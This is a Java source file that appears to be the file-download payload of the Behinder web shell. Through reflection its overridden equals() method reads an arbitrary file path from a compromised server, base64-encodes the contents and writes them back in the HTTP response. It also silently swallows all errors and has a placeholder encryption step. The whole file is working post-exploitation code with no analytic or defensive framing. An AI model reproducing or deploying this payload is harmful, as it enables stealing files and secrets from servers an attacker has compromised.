package net.rebeyond.behinder.payload.java;

import java.lang.reflect.Method;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;

public class FileDownload {
    public static String path;
    public static String payloadBody;

    private byte[] Encrypt(byte[] data) throws Exception {
        return data;
    }

    private static String b64(String s) throws Exception {
        return Base64.getEncoder().encodeToString(s.getBytes("UTF-8"));
    }

    public boolean equals(Object obj) {
        try {
            Object resp = obj.getClass().getMethod("getResponse").invoke(obj);
            String json;
            try {
                byte[] data = Files.readAllBytes(Paths.get(path));
                String inner = Base64.getEncoder().encodeToString(data);
                json = "{\"status\":\"" + b64("success") + "\",\"msg\":\"" + b64(inner) + "\"}";
            } catch (Exception e) {
                json = "{\"status\":\"" + b64("fail") + "\",\"msg\":\"" + b64(String.valueOf(e)) + "\"}";
            }
            byte[] enc = Encrypt(json.getBytes("UTF-8"));
            Object os = resp.getClass().getMethod("getOutputStream").invoke(resp);
            os.getClass().getMethod("write", byte[].class).invoke(os, (Object) enc);
            os.getClass().getMethod("flush").invoke(os);
        } catch (Throwable t) {
        }
        return true;
    }

    public int hashCode() {
        return 1;
    }
}
